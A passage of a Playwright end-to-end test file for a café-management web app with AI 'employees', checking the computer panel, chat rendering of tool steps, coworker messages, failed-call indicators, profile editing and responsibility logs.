  await expect(thread.locator('[data-slot="terminal-block"]')).toHaveCount(0);
  await expect(thread).not.toContainText("python3");
  // A picture that did not arrive can be asked for again.
  await expect(thread.getByText("This picture could not be loaded.")).toBeVisible();
  await thread.getByRole("button",{name:"Retry",exact:true}).click();
  // A screenshot the employee shared is a picture in chat.
  await expect(thread.getByRole("img",{name:"Screenshot shared by your employee"})).toBeVisible();
  await expect(thread.getByText("The browser screenshot is unavailable.")).toHaveCount(0);
  await expect(page.locator("iframe.desktop-viewer")).toHaveCount(0);
  await expect(page.getByRole("button",{name:/^(Larger|Smaller|Show computer)$/})).toHaveCount(0);
  await expect(page.getByRole("button",{name:/Check a source in the shared browser/})).toHaveCount(0);
  const pane=page.getByRole("complementary",{name:"Computer",exact:true});
  await expect(pane).toHaveCount(0);
  // Two ways in, one panel: the header's computer icon and the step line's Open computer.
  await expect(page.getByRole("button",{name:"Open computer",exact:true})).toHaveCount(2);
  await page.getByRole("button",{name:"Open computer",exact:true,description:"Computer"}).click();
  await expect(pane).toBeVisible();
  await expect(pane.getByRole("region",{name:"Hosted computer"})).toHaveCount(0);
  await expect(pane.getByText(/OpenAI hosted computer/)).toHaveCount(0);
  await expect(pane.getByLabel("Café computer",{exact:true})).toBeVisible();
  await capture(page,"cafe-computer-panel",testInfo);
  if (desktop(testInfo)) {
    await pane.getByRole("button",{name:"Expand computer pane"}).click();
    await expect(pane).toHaveClass(/computer-expanded/);
    const box=await pane.boundingBox(), viewport=page.viewportSize();
    // The panel's own Expand fills the window beside nothing (PR 163, F2).
    expect(box.width).toBeGreaterThan(viewport.width*0.7);
    expect(box.height).toBeGreaterThan(viewport.height*0.9);
    await capture(page,"cafe-computer-expanded",testInfo);
    await pane.getByRole("button",{name:"Restore computer pane"}).click();
  }
  await pane.getByRole("button",{name:"Take control",exact:true}).click();
  await expect(pane.getByText(/You're in control/)).toBeVisible();
  // Private control survives a look at another tab: the screen stays mounted and keeps checking in.
  await pane.getByRole("tab",{name:"Terminal"}).click();
  await pane.getByRole("tab",{name:"Screen"}).click();
  await expect(pane.getByText(/You're in control/)).toBeVisible();
  expect(actions.filter(type=>type==="take")).toHaveLength(1);
  // Turning off shows its progress at once (PR 163, F3).
  await pane.getByRole("button",{name:"Turn off computer"}).click();
  await expect(pane.getByRole("button",{name:"Turning off…"})).toBeVisible();
  await expect(pane.getByText("The café computer is off. Its sign-ins and files are kept.")).toBeVisible();
  await pane.getByRole("tab",{name:"Terminal"}).click();
  await expect(pane.locator('[data-slot="terminal-block"]')).toContainText("1588225");
  await capture(page,"cafe-computer-terminal",testInfo);
  await pane.getByRole("tab",{name:"Files"}).click();
  await expect(pane.getByRole("button",{name:"Download report.csv"})).toBeVisible();
  const download=page.waitForEvent("download");
  await pane.getByRole("button",{name:"Download report.csv"}).click();
  expect((await download).suggestedFilename()).toBe("report.csv");
  await pane.locator('input[type="file"]').setInputFiles({ name: "owner.txt", mimeType: "text/plain", buffer: Buffer.from("fixture input") });
  await pane.getByRole("button",{name:"Upload file"}).click();
  await expect(pane.getByRole("button",{name:"Download uploads/owner.txt"})).toBeVisible();
  await noHorizontalScroll(page);
  await capture(page,"cafe-computer-files",testInfo);
  expect(actions).toEqual(expect.arrayContaining(["view","take","stop","files","download","upload"]));
  expect(actions).not.toContain("start");

  // The employee's request shows the live screen in its own card, beside what the owner can do.
  waiting=true; off=false;
  await page.reload();
  const asking=thread.getByRole("region",{name:"Luna needs your help on the computer"});
  await expect(asking).toContainText("Sign in to the supplier's page",{timeout:30_000});
  await expect(asking.locator('iframe[title="Café computer, live"]')).toBeVisible();
  for(const name of ["Take over","I’m done","Decline"])await expect(asking.getByRole("button",{name,exact:true})).toBeVisible();
  await noHorizontalScroll(page);
  await asking.scrollIntoViewIfNeeded();
  await capture(page,"cafe-computer-card",testInfo);
  // Done is only done: it never lets a page send. With something held, the same place asks for exactly that.
  actions.length=0;
  await asking.getByRole("button",{name:"I’m done",exact:true}).click();
  await expect.poll(()=>actions.filter(type=>type!=="view")).toEqual(["done"]);
  held=["https://fixture.test"]; actions.length=0;
  await page.reload();
  await asking.getByRole("button",{name:"Allow sending",exact:true}).click({timeout:30_000});
  await expect.poll(()=>actions.filter(type=>type!=="view")).toEqual(["allow"]);
  held=undefined;

  // Take over on the employee's request works again after the panel lost its connection to the computer.
  waiting=true; lost=true; off=false; actions.length=0;
  await page.reload();
  const take=thread.getByRole("button",{name:"Take over",exact:true});
  await take.click();
  await expect(pane.getByText("The connection to the café computer was lost.")).toBeVisible();
  expect(actions).not.toContain("take");
  lost=false;
  // Beside the open computer the card has no buttons, so there is one place to go on. On a phone the owner can also start over from the card.
  if(desktop(testInfo)){await expect(take).toHaveCount(0);await pane.getByRole("button",{name:"Reconnect",exact:true}).click();}
  else{await pane.getByRole("button",{name:"Back",exact:true}).click();await take.click();}
  await expect(pane.getByText(/You're in control/)).toBeVisible();
  expect(actions.filter(type=>type==="take")).toHaveLength(1);
  // In control, giving it back is the answer: the card offers no other that would leave the computer locked.
  await expect(thread.getByRole("button",{name:/^(I’m done|Allow sending|Decline)$/})).toHaveCount(0);
  await expect(pane.getByRole("button",{name:"Give control back to Luna",exact:true})).toBeVisible();
});

test("an answer opens with the employee's words, whose face moves once and only for the newest answer in view", async ({ page }, testInfo) => {
  // The older answer was saved with the library's source card, which employees are no longer offered.
  const spec = (says, cited) => ({ root: "card", elements: {
    card: { type: "Card", props: {}, children: ["verdict", "row", "next", ...(cited ? ["source"] : [])] },
    ...(cited ? { source: { type: "Citation", props: { title: "Orders guide", url: "https://example.com/orders" } } } : {}),
    verdict: { type: "Verdict", props: { status: "unsure", says, figure: "$2,870", figureNote: "so far", catch: { title: "Water bill is missing", detail: "The profit goes down when it comes." } } },
    row: { type: "Row", props: {}, children: ["sales", "costs", "rent"] },
    sales: { type: "Fact", props: { label: "Sales", value: "$38,400", delta: "+6%", trend: "up", upIsGood: true } },
    costs: { type: "Fact", props: { label: "Costs", value: "$35,530", delta: "+8%", trend: "up", upIsGood: false } },
    rent: { type: "Fact", props: { label: "Rent", value: "$2,870", delta: "+2%", trend: "up" } },
    next: { type: "Alert", props: { variant: "info", title: "Next step", description: "Ask for the water bill." } } } });
  // What the app sends an employee when the owner writes on a plan, as saved conversations hold it.
  const aboutPlan = "The owner wrote about this plan. Their words are not a yes or a no to it: Offer a pastry with each drink on Monday.\n"
    + JSON.stringify({ decision: { id: "8b0c7c1e-3a53-4f4e-9c53-0d6f3c1f9a10", revision: 1 }, ownerWords: "try Tuesday" });
  await page.route("**/api/managed-conversations/*/events", async route => {
    const response = await route.fetch({ url: route.request().url().replace(/\/events$/, "") });
    const history = await response.json();
    if (!history.items) return route.fulfill({ response });
    history.status = "idle";
    for (const [turn, says] of [["earlier", "October was close"], ["newest", "You made a profit"]]) {
      const input = { title: turn, spec: spec(says, turn === "earlier") };
      const read = (id, server_label, name, source) => ({ id: turn + id, turn_id: turn, type: "mcp_call", status: "completed", server_label, name, failed: false, source });
      history.items.push({ id: turn + "-ask", turn_id: turn, type: "message", role: "user", status: "completed", content: [{ type: "input_text", text: turn === "newest" ? "Did we make money?" : aboutPlan }] },
        ...(turn === "newest" ? [read("-till", "aicafe", "toast_locations", "toast"), read("-mail", "google_gmail", "search_threads", "google_gmail")] : []),
        { id: turn + "-card", turn_id: turn, type: "mcp_call", status: "completed", server_label: "aicafe", name: "render_spec", arguments: input,
          output: { ok: true, title: turn, version: 1, elementCount: 7, issues: [], feedback: "" } });
    }
    await route.fulfill({ contentType: "text/event-stream", body: "data: " + JSON.stringify({ type: "aicafe.session.snapshot", history }) + "\n\n" });
  });
  // Every time any face starts to speak, whenever that is.
  await page.addInitScript(() => {
    window.spoke = [];
    new MutationObserver(changes => { for (const { target } of changes) if (target.classList?.contains("speaking")) window.spoke.push(target.textContent); })
      .observe(document, { subtree: true, attributes: true, attributeFilter: ["class"] });
  });
  await signIn(page);
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  const newest = page.locator(".verdict", { hasText: "You made a profit" });
  const older = page.locator(".verdict", { hasText: "October was close" });
  // Out of the owner's sight, the newest answer waits. The older one says nothing at all.
  await older.scrollIntoViewIfNeeded();
  // The owner reads their own words over the plan they are about, and nothing the app wrote around them.
  const said = page.locator('[data-slot="aui_user-message-root"]:visible', { hasText: "try Tuesday" });
  await expect(said.locator(".aui-user-message-content")).toHaveText("try Tuesday");
  await expect(said.locator(".msg-quote")).toHaveText("Offer a pastry with each drink on Monday.");
  await expect(said).not.toContainText(/ownerWords|not a yes or a no/);
  await capture(page, "own-words-on-plan", testInfo);
  // Its source card is still there, without a box.
  const cited = page.locator('[data-aui="citation"]:visible');
  await expect(cited).toContainText("Orders guide");
  expect(await cited.evaluate(e => getComputedStyle(e).borderTopWidth)).toBe("0px");
  await page.waitForTimeout(600);
  await newest.scrollIntoViewIfNeeded();
  await expect(newest).toContainText("$2,870");
  await expect(newest).toContainText("Water bill is missing");
  await expect(newest.locator(".face")).toHaveAttribute("data-sign", "unsure");
  // Where it comes from is one small line of plain text, and only under the answer that read something.
  const line = page.locator(".answer-source");
  await expect(line).toHaveText(["Sources: Toast, Gmail"]);
  await expect(line.locator("a, button")).toHaveCount(0);
  // Every number card is there, also one that happens to equal the answer. A change nobody judged has no good or bad colour.
  const change = async label => page.locator('[data-aui="fact"]:visible', { hasText: label }).last().locator('[data-aui="fact-delta"]').evaluate(e => getComputedStyle(e).backgroundColor);
  const [good, bad, unjudged] = [await change("Sales"), await change("Costs"), await change("Rent")];
  expect(new Set([good, bad, unjudged]).size).toBe(3);
  await noHorizontalScroll(page);
  await capture(page, "answer-verdict", testInfo);
  await expect.poll(() => page.evaluate(() => window.spoke.length)).toBe(1);
  await expect(page.locator(".speaking")).toHaveCount(0, { timeout: 5000 });
  // Scrolled away and back, or the older answer brought into view: nobody speaks again.
  await older.scrollIntoViewIfNeeded();
  await page.waitForTimeout(600);
  await newest.scrollIntoViewIfNeeded();
  await page.waitForTimeout(600);
  expect(await page.evaluate(() => window.spoke)).toEqual([expect.stringContaining("You made a profit")]);
  const moving = () => page.evaluate(() => document.getAnimations().filter(a => a.playState === "running").map(a => a.animationName ?? a.constructor.name));
  await expect.poll(moving, { timeout: 10_000 }).toEqual([]);
  // Home is as still: its light is drawn once.
  await page.unrouteAll({ behavior: "wait" });
  await page.goto(url() + "/#home");
  await expect(page.locator(".lede")).toBeVisible();
  await expect.poll(moving, { timeout: 25_000 }).toEqual([]);
});

test("a conversation continues through a streamed widget and two native questions", async ({ page }, testInfo) => {
  await signIn(page);
  await page.getByRole("textbox", { name: /Message Luna/ }).fill("Hello");
  await page.keyboard.press("Enter");
  await expect(page.getByText("I'll post what I find here, even if you close the app.",{exact:true})).toBeVisible({timeout:30000});
  const threadUrl = page.url();
  const send = async (message) => {
    await page.getByRole("textbox", { name: /Message Luna/ }).fill(message);
    await page.locator(".aui-composer-root").getByRole("button", { name: "Send", exact: true }).click();
  };
  await send("Fixture native widget report");
  // The shared native-widget fixture now includes delegation, two specs, reasoning and a chart before its final text.
  await expect(page.getByText("Fixture chart and widget ready.")).toBeVisible({ timeout: 30000 });
  await expect(page.locator(".aui-composer-root").getByRole("button", { name: "Stop", exact: true })).toHaveCount(0);
  const frame = page.locator('[data-gf-widget="fixture_local_state"]').frameLocator("iframe");
  await frame.getByRole("button", { name: "Add locally" }).click();
  await expect(frame.getByText("Total: 5", { exact: true })).toBeVisible();
  await send("Make sure our next oat milk delivery is covered");
  const day = page.getByRole("button", { name: "Tuesday", exact: true });
  await expect(day).toBeEnabled();
  await page.reload();
  await expect(day).toBeEnabled();
  // The question outlives its turn; writing again supersedes it and the new question is the one to answer.
  await expect(page.locator(".aui-composer-root").getByRole("button", { name: "Stop", exact: true })).toHaveCount(0);
  await send("Make sure our next oat milk delivery is covered");
  const asked = page.locator(".owner-request, .decision", { hasText: "Which day should I verify deliveries?" });
  await expect(asked).toHaveCount(2, { timeout: 15_000 });
  await expect(asked.first()).toContainText("Closed without an answer");
  await expect(day).toHaveCount(1);
  await answerQuestion(asked.last(), { choose: "Tuesday" });
  await expect(page.getByText(/I'll go ahead with/).last()).toContainText("Tuesday");
  await page.reload();
  await expect(page.getByText(/I'll go ahead with/).last()).toContainText("Tuesday");
  expect(page.url()).toBe(threadUrl);
  await capture(page, "native-lifecycle-reopened", testInfo);
});

// One real owner journey, exercised in Chromium desktop/mobile and WebKit.
// Deliberate HTTP delay isolates presentation from provider execution latency.
// The browser measures rendered DOM on animation frames, not Playwright poll time.
test("café computer work is one line in chat, without its code, and never opens a viewer inline",async({page},testInfo)=>{
  await signIn(page);
  const pane=page.getByRole("complementary",{name:"Computer",exact:true});
  const input=page.locator(".aui-composer-root textarea");
  const send=async text=>{
    await input.fill(text);
    const button=page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true});
    await expect(button).toBeEnabled();
    await button.click();
  };
  await send("Hello");
  await expect(page.getByText("I'll post what I find here, even if you close the app.",{exact:true})).toBeVisible({timeout:30000});
  const opened=[];
  await page.exposeFunction("recordComputerPane",()=>opened.push(true));
  await page.evaluate(()=>{
    const observer=new MutationObserver(()=>{
      if(document.querySelector('aside[aria-label="Computer"]')) void window.recordComputerPane();
    });
    observer.observe(document.body,{childList:true,subtree:true});
  });
  await send("Fixture terminal only");
  await expect(page.getByText("Terminal-only report ready.",{exact:true})).toBeVisible({timeout:30000});
  // A command is one line in chat; its code and output are in the panel's Terminal tab.
  await expect(page.getByText("1 step on the café computer",{exact:true})).toBeVisible();
  await expect(page.locator('[data-slot="terminal-block"]')).toHaveCount(0);
  await expect(pane).toHaveCount(0);
  expect(opened).toHaveLength(0);
  await expect(page.getByRole("button",{name:"View computer activity",exact:true})).toHaveCount(0);
  await capture(page,"terminal-only-no-computer",testInfo);
  await send("Fixture browser only");
  await expect(page.getByText("Browser-only task ready.",{exact:true})).toBeVisible({timeout:30000});
  // A computer step is one line in chat; the live computer is only in the panel, never inline.
  await expect(page.getByText(/1 step on the café computer · synthetic\.example/)).toBeVisible();
  await expect(page.locator("iframe.desktop-viewer")).toHaveCount(0);
  await expect(pane).toHaveCount(0);
  expect(opened).toHaveLength(0);
  await capture(page,"browser-step-in-chat",testInfo);
});


test("native sign-in history does not infer closure without a matching result", async ({page},testInfo) => {
  await signIn(page);
  const composer=page.locator(".aui-composer-root textarea");
  await composer.fill("Fixture sign-in history evidence");
  await page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true}).click();
  await expect(page.getByText("Sign-in history evidence recorded.",{exact:true})).toBeVisible({timeout:30000});
  const card=origin=>page.getByRole("group",{name:"Website sign-in",exact:true}).filter({hasText:origin});
  const check=async()=>{
    const pending=card("https://unconfirmed.example.test");
    await expect(pending).toContainText("Sign-in request status not confirmed.");
    await expect(pending.getByRole("status")).toHaveCount(0);
    await expect(pending.getByRole("button")).toHaveCount(0);
    await expect(card("https://submitted.example.test").getByRole("status")).toHaveText("Sign-in details received. Access not yet confirmed.");
    await expect(card("https://cancelled.example.test").getByRole("status")).toHaveText("Sign-in cancelled.");
    await expect(page.getByText("fixture-private-history-secret")).toHaveCount(0);
  };
  await check();
  await page.reload();
  await check();
});

test("coworker messages open only on request in both directions", async ({page}, testInfo) => {
  let revised = false;
  const request = {senderName:"Luna", senderId:"luna", recipientName:"Leo", recipientId:"leo", messageId:"count", message:"Count sealed cases.\nInclude the pantry.",status:"replied"};
  const reply = {senderName:"Leo", senderId:"leo", recipientName:"Luna", recipientId:"luna", messageId:"answer",replyTo:"count",message:"Five sealed cases in total.",status:"delivered"};
  // Isolate rendering with the same verified receipt shape as projectColleagueMessages.
  await page.route(/\/api\/managed-conversations\/[^/?]+\/events$/, async route => {
    const response = await route.fetch({url:route.request().url().replace(/\/events$/,"")});
    const history = await response.json();
    if (!history.items) return route.fulfill({response});
    const turn = {status:"completed",turn_id:"send"};
    const step = { ...turn,type:"mcp_call",server_label:"aicafe",name:"cafe_knowledge",arguments:{},output:{count:5} };
    history.items.push(
      ...(revised ? [{...step,id:"before-step"}] : []),
      {...turn,id:"msg-out",type:"mcp_call",server_label:"aicafe",name:"message_coworker",arguments:{message:request.message},output:{status:"delivered"},colleague:request},
      ...(revised ? [
        {...step,id:"after-step"},
        {...turn,id:"earlier",type:"message",role:"assistant",phase:"final_answer",content:[{type:"output_text",text:"Initial count."}]}
      ] : []),
      {...turn,turn_id:"receive",id:"msg-in",role:"user",type:"message",phase:null,content:[{type:"input_text",text:reply.message}],colleague:reply},
      {...turn,turn_id:"receive",id:"result",role:"assistant",type:"message",phase:"final_answer",content:[{type:"output_text",text:revised ? "**Five sealed cases** verified." : "Inventory verified."}]}
    );
    return route.fulfill({contentType:"text/event-stream",body:"data: "+JSON.stringify({type:"aicafe.session.snapshot",history})+"\n\n"});
  });
  await signIn(page);
  if (!desktop(testInfo)) await page.getByRole("button",{name:/Open menu/}).click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expect(page.getByText("Inventory verified.",{exact:true})).toBeVisible({timeout:15000});
  await expect(page.locator('[data-slot="aui_message-text"]').filter({ hasText: "Inventory verified." })).toBeVisible();
  await expect(page.locator('[data-slot="reasoning-trigger"]')).toHaveCount(0);
  const cards = page.locator(".coworker-card");
  await expect(cards).toHaveCount(1);
  await expect(page.getByText(request.message,{exact:true})).toHaveCount(0);
  await expect(page.getByText(reply.message,{exact:true})).toHaveCount(0);
  await capture(page,"coworker-closed",testInfo);
  const trigger=cards.getByRole("button",{name:/Luna to Leo/});
  await expect(trigger.getByRole("status")).toHaveText("Reply received");
  await expect(trigger).toHaveAttribute("aria-expanded","false");
  const box = await cards.boundingBox();
  const answer = await page.locator('[data-slot="aui_message-text"]').filter({hasText:"Inventory verified."}).boundingBox();
  const gap = answer.y - box.y - box.height;
  expect(gap).toBeGreaterThanOrEqual(4);
  expect(gap).toBeLessThanOrEqual(20);
  await trigger.click();
  for (const entry of [request,reply]) {
    await expect(cards.getByText(entry.senderName,{exact:true})).toBeVisible();
    await expect(cards.getByText(entry.message,{exact:true})).toBeVisible();
  }
  await capture(page,"coworker-open",testInfo);
  await noHorizontalScroll(page);
  await trigger.press("Enter");
  await expect(trigger).toHaveAttribute("aria-expanded","false");
  // The sender can publish an answer and get a correction in another native turn.
  revised = true;
  await page.reload();
  await expect(page.locator('[data-slot="aui_message-text"] strong').filter({hasText:"Five sealed cases"})).toBeVisible({timeout:20000});
  await expect(cards).toHaveCount(1);
  const sender = page.locator('[data-slot=aui_assistant-message-root]').filter({has:cards});
  await expect(sender.locator('[data-slot=tool-group-trigger]')).toHaveCount(1);
  await expect(sender.getByRole("button",{name:/2 steps/})).toBeVisible();
  await expect(sender.getByText("Initial count.")).toBeHidden();
  await sender.getByRole("button",{name:"Earlier answer"}).click();
  await expect(sender.getByText("Initial count.")).toBeVisible();
  await sender.getByRole("button",{name:/2 steps/}).click();
  await expect(sender.locator('[data-slot="tool-group-content"]')).toBeVisible();
  await capture(page,"coworker-revised",testInfo);
  await noHorizontalScroll(page);
});

test("a collapsed tool group still shows when a call failed", async ({page}, testInfo) => {
  // A failed provider-side tool call (for example an MCP server that never loaded) must stay visible without opening the group.
  await page.route(/\/api\/managed-conversations\/[^/?]+\/events$/, async route => {
    // The page cancels superseded stream requests; a cancelled one has nothing left to rewrite.
    const response = await route.fetch({url:route.request().url().replace(/\/events$/,"")}).catch(() => undefined);
    const history = await response?.json().catch(() => undefined);
    if (!response || !history?.items) return route.fulfill(response ? {response} : {status:204}).catch(() => undefined);
    const turn = {status:"completed",turn_id:"send"};
    history.items.push(
      {...turn,id:"ok-call",type:"mcp_call",server_label:"aicafe",name:"cafe_knowledge",arguments:{},output:{count:5}},
      {...turn,id:"bad-call",type:"mcp_call",server_label:"aicafe",name:"cafe_sales",arguments:{},failed:true},
      // The same plan refused and then saved: nothing was left undone. Another plan that was refused still counts.
      {...turn,id:"plan-refused",type:"mcp_call",server_label:"aicafe",name:"propose_plan",arguments:{id:"plan"},failed:true},
      {...turn,id:"other-refused",type:"mcp_call",server_label:"aicafe",name:"propose_plan",arguments:{id:"other"},failed:true},
      {...turn,id:"plan-saved",type:"mcp_call",server_label:"aicafe",name:"propose_plan",arguments:{id:"plan"},output:{id:"plan"}},
      {...turn,id:"result",role:"assistant",type:"message",phase:"final_answer",content:[{type:"output_text",text:"Sales could not be read."}]}
    );
    return route.fulfill({contentType:"text/event-stream",body:"data: "+JSON.stringify({type:"aicafe.session.snapshot",history})+"\n\n"}).catch(() => undefined);
  });
  await signIn(page);
  if (!desktop(testInfo)) await page.getByRole("button",{name:/Open menu/}).click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expect(page.getByText("Sales could not be read.",{exact:true})).toBeVisible({timeout:15000});
  const group = page.locator('[data-slot=tool-group-trigger]');
  await expect(group).toHaveCount(1);
  await expect(group).toContainText("5 steps");
  await expect(group.locator('[data-slot=tool-group-failed]')).toHaveText("2 didn’t work");
  await capture(page,"tool-group-failed",testInfo);
});

test("an active profile distinguishes a pending catalog from an outage and recovers", async ({ page }, testInfo) => {
  let release;
  const gate = new Promise(resolve => { release = resolve; });
  await page.route("**/api/managed-conversations", async route => {
    if (route.request().method() !== "GET") return route.continue();
    await gate;
    // The app also tries again by itself whenever something changes. Only the owner's Retry gets through.
    if (!await page.evaluate(() => window.retried)) return route.abort("failed");
    return route.continue();
  });
  const profile = page.locator(".profile-hero");
  const status = profile.locator(".mood");
  try {
    await signIn(page);
    if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
    await page.locator(".rail .emp-item", { hasText: "Luna" }).click();
    await expect(status).toHaveText("Active · Checking activity…");
    await expect(page.locator(".pulse-row .tnum")).toHaveText(["…", "…", "…"]);
    await expect(profile.getByText("Retry")).toHaveCount(0);
    await page.locator(".g-row", { hasText: "Routines" }).click();
    await expect(page.getByText("Checking for the latest schedule.")).toBeVisible();
    await page.getByRole("button", { name: "Back to Luna" }).click();
    await noHorizontalScroll(page);
    await page.screenshot({ path: path.join(shots, testInfo.project.name + "-activity-loading.png") });
    await page.locator(".pulse-row button", { hasText: "Needs you" }).click();
    await expect(page.getByText("Checking activity…", { exact: true })).toBeVisible();
    await expect(page.getByText("Nothing needs you.")).toHaveCount(0);
    await page.getByRole("button", { name: "Back to Luna" }).click();
  } finally { release(); }
  await expect(status).toHaveText("Activity unavailable");
  await page.evaluate(() => addEventListener("click", event => {
    if (event.target.closest("button")?.textContent === "Retry") window.retried = true;
  }, true));
  await profile.getByRole("button", { name: "Retry" }).click();
  await expect(status).toHaveText(/Ready for work|Waiting for you|Working/, { timeout: 15000 });
  await expect(profile.getByText("Retry")).toHaveCount(0);
});

test("employee edits confirm a successful save and retain failed edits", async ({page},testInfo)=>{
  await signIn(page);
  if (!desktop(testInfo)) await page.getByRole("button",{name:/Open menu/}).click();
  await page.locator(".rail .emp-item",{hasText:"Luna"}).click();
  await page.getByRole("button",{name:"Edit",exact:true}).click();
  const name=page.locator("#f-name");
  const original=await name.inputValue();
  await name.fill("Luna Test");
  const path="**/api/workforce/*";
  const save=page.getByRole("button",{name:"Save",exact:true});
  await page.route(path, route=>route.request().method()==="PATCH" ? route.fulfill({status:409,json:{error:"Please retry this edit."}}) : route.continue());
  await save.click();
  await expect(page.locator("form [role=alert]")).toBeVisible();
  await expect(name).toHaveValue("Luna Test");
  await expect(save).toBeEnabled();
  await page.unroute(path);
  const pending=await holdNextRequest(page,path,r=>r.method()==="PATCH");
  try {
    await save.click();
    await pending.started;
    await expect(page.getByRole("button",{name:"Saving…"})).toBeDisabled();
    await expect(page.getByText("Profile saved",{exact:true})).toHaveCount(0);
  } finally { pending.release(); }
  await expect(page.locator(".profile-hero h1")).toHaveText("Luna Test",{timeout:15000});
  await expect(page.locator(".profile-hero [role=status]",{hasText:"Profile saved"})).toBeVisible();
  await pending.unroute();
  await capture(page,"employee-confirmed",testInfo);
  await page.getByRole("button",{name:"Edit",exact:true}).click();
  await name.fill(original);
  await save.click();
  await expect(page.locator(".profile-hero h1")).toHaveText(original);
  await noHorizontalScroll(page);
});

test("a starter's responsibilities are read-only and each opens its results by day", async ({page},testInfo)=>{
  const share = async (id, day, lesson, status) => {
    const saved = page.waitForRequest(r=>r.url().includes("/api/workforce") && !!r.headers().authorization);
    await page.reload();
    const {authorization} = (await saved).headers();
    const response = await page.request.post(url()+"/api/workforce/cafe-knowledge",{headers:{authorization},data:{
      id:crypto.randomUUID(),subject:id+" "+day,topic:"Program result",lesson,source:"Fixture waste log",conceptIds:[id],effectiveFrom:day,status}});
    expect(response.status()).toBe(201);
  };
  await signIn(page);
  const day = desktop(testInfo) ? "2026-12-12" : "2026-12-13";
  const lesson = "Found 10 wasted drinks, about $42. Most were remade lattes"+(desktop(testInfo)?".":" again.");
  // The phone run records an estimate, which must not read as an established result.
  await share("AICAFE:waste",day,lesson,desktop(testInfo)?"confirmed":"proposed");
  const open = async () => {
    if (!desktop(testInfo)) await page.getByRole("button",{name:/Open menu/}).click();
    await page.locator(".rail .emp-item",{hasText:"Maya"}).click();
  };
  const log = "**/cafe-knowledge?search=AICAFE";
  await page.route(log,route=>route.fulfill({status:500,json:{error:"Fixture read failure"}}));
  await page.reload();
  await open();
  await expect(page.getByRole("button",{name:/Role and objectives/})).toHaveCount(0);
  await page.getByRole("button",{name:/^Responsibilities/}).click();
  await expect(page.getByRole("button",{name:/Supplier prices/})).toBeVisible();
  await capture(page,"responsibilities",testInfo);
  await page.getByRole("button",{name:/Identifying waste/}).click();
  await expect(page.getByRole("heading",{name:"Identifying waste"})).toBeVisible();
  await expect(page.getByText("These results couldn't be loaded just now.")).toBeVisible();
  await expect(page.getByText(/No results yet/)).toHaveCount(0);
  await page.unroute(log);
  await page.getByRole("button",{name:"Retry"}).click();
  await expect(page.getByText(lesson)).toBeVisible();
  await expect(page.locator(`time[datetime="${day}"]`)).toBeVisible();
  await expect(page.locator(".g-row",{hasText:lesson}).getByText("Not confirmed yet")).toHaveCount(desktop(testInfo)?0:1);
  await expect(page.locator(".mgmt input, .mgmt textarea")).toHaveCount(0);
  await noHorizontalScroll(page);
  await capture(page,"responsibility-log",testInfo);
  await page.emulateMedia({colorScheme:"dark"});
  await capture(page,"responsibility-log-dark",testInfo);
  await page.emulateMedia({colorScheme:"light"});
  // One Back button, one level at a time. A reload and the browser's own Back agree with it.
  const back = page.getByRole("button",{name:/^Back/});
  await expect(back).toHaveCount(1);
  await page.reload();
  await expect(page.getByText(lesson)).toBeVisible();
  // A responsibility goes back to the Responsibilities screen, and that screen back to the profile.
  await expect(back).toHaveAccessibleName("Back to Responsibilities");
  await back.click();
  await expect(page.getByRole("heading",{name:"Responsibilities"})).toBeVisible();
  await page.getByRole("button",{name:/Running out of stock/}).click();
  await expect(page.getByText(/No results yet/)).toBeVisible();
  await page.goBack();
  await expect(page.getByRole("heading",{name:"Responsibilities"})).toBeVisible();
  await expect(back).toHaveAccessibleName("Back to Maya");
  await back.click();
  await expect(page.locator(".profile-hero h1")).toHaveText("Maya");
  await expect(back).toHaveCount(1);
  await expect(back).toHaveAccessibleName("Back to team");
  for (const name of [/^Edit$/,/^Routines/,/^Learned from you/,/^Files/,/^Conversations/,/^Colleagues/,/In progress$/,/Needs you$/,/Finished$/]) {
    await page.locator(".mgmt").getByRole("button",{name}).click();
    await expect(page.locator(".sub-h h1")).toBeVisible();
    await expect(back).toHaveCount(1);
    await back.click();
    await expect(page.locator(".profile-hero h1")).toHaveText("Maya");
  }
  await back.click();
  await expect(page.getByRole("heading",{name:"Team",exact:true})).toBeVisible();
});

test("a failed native colleague call keeps the original failed-tool presentation", async ({page},testInfo) => {
  await signIn(page);
  const composer=page.locator(".aui-composer-root textarea");
  await composer.fill("Fixture failed colleague delivery");
  await page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true}).click();
  await expect(page.getByText("The colleague was unavailable.",{exact:true})).toBeVisible({timeout:30000});
  const failure=page.locator('[data-slot="tool-fallback-trigger"]').filter({hasText:"Didn’t work"});
  await expect(failure).toHaveCount(1);
  await expect(failure).toBeVisible();
  await expect(page.getByRole("status").filter({hasText:"Delivery unconfirmed"})).toHaveCount(0);
  await page.reload();
  await expect(failure).toBeVisible();
  await expect(page.getByRole("status").filter({hasText:"Delivery unconfirmed"})).toHaveCount(0);
});

// Native reference: use installed Assistant UI primitives/runtime without the
// AI Cafe adapter, thread promotion, indicators or any paid provider request.
// The existing Vite dependency bundles this disposable page for Playwright only.
test("native conversation reference preserves nodes and cancels the adapter", async ({page}, testInfo) => {
  const directory=fs.mkdtempSync(path.join(path.resolve(__dirname,"../../.next"),"native-reference-"));
  try {
    const entry=path.join(directory,"entry.jsx");
    fs.writeFileSync(entry,`import React from "react";
import {createRoot} from "react-dom/client";
import {AssistantRuntimeProvider,useLocalRuntime,ThreadPrimitive,MessagePrimitive,ComposerPrimitive,AuiIf,useAuiState} from "@assistant-ui/react";
const adapter={async *run({abortSignal}) {
  window.nativeRuns=(window.nativeRuns||0)+1;
  if(window.nativeRuns===1) {
    await new Promise(resolve=>{ if(abortSignal.aborted) resolve(); else abortSignal.addEventListener("abort",resolve,{once:true}); });
    window.nativeAborts=(window.nativeAborts||0)+1;
    return;
  }
  yield {content:[{type:"text",text:"Reference reply"}]};
}};
function Row(){
  const role=useAuiState(s=>s.message.role);
  const text=useAuiState(s=>s.message.content.filter(p=>p.type==="text").map(p=>p.text).join(""));
  return <MessagePrimitive.Root data-role={role}>{text}</MessagePrimitive.Root>;
}
function App(){
  const runtime=useLocalRuntime(adapter);
